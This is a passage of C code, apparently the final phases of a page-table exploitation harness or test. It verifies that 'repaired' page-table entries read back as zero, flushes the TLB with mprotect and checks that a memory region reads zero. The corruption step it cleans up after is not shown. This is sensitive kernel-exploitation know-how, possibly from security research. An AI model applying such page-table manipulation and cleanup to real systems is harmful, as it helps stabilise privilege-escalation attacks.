                int ok = (rc == 0 && olen[2*k] == 4 && memcmp(out[2*k], &lo_exp, 4) == 0 &&
                          olen[2*k+1] >= 1 && out[2*k+1][0] == hi_exp);
                logmsg("readback PTE[%d] pte_zero_ok=%d", chk[i], ok);
                if (!ok) rb_ok = 0;
            }
        }
    }
    ccs_hist_remove();
    check(rb_ok, "selfmap_repair_verified_99163"); tmark("repair_readback");

    /* Phase 11: TLB flush + verify region reads zero */
    logmsg("phase11: TLB flush + verify");
    int mp1 = mprotect(region, 2u << 20, PROT_NONE);
    int mp2 = mprotect(region, 2u << 20, PROT_READ);
    logmsg("mprotect rc=%d/%d errno=%d", mp1, mp2, errno);
    volatile uint64_t v0 = *(volatile uint64_t *)(region + 0x0000);
    volatile uint64_t v1 = *(volatile uint64_t *)(region + 0x1000);
    volatile uint64_t v2 = *(volatile uint64_t *)(region + 16 * 0x1000);
    volatile uint64_t v3 = *(volatile uint64_t *)(region + 0x11000);
    volatile uint64_t v4 = *(volatile uint64_t *)(region + 44 * 0x1000);
    volatile uint64_t v5 = *(volatile uint64_t *)(region + 300 * 0x1000);
    logmsg("post-repair reads: r0=0x%llx r1=0x%llx r16=0x%llx rS=0x%llx r44=0x%llx r300=0x%llx",
           (unsigned long long)v0, (unsigned long long)v1, (unsigned long long)v2,
           (unsigned long long)v3, (unsigned long long)v4, (unsigned long long)v5);
    check(mp1 == 0 && mp2 == 0 && v0 == 0 && v1 == 0 && v2 == 0 && v3 == 0 && v4 == 0 && v5 == 0,
          "post_repair_reads_zero");

    cleanup();
    logmsg("RESULT fail_count=%d", g_fail); tmark("end");
    return g_fail ? 1 : 0;
}
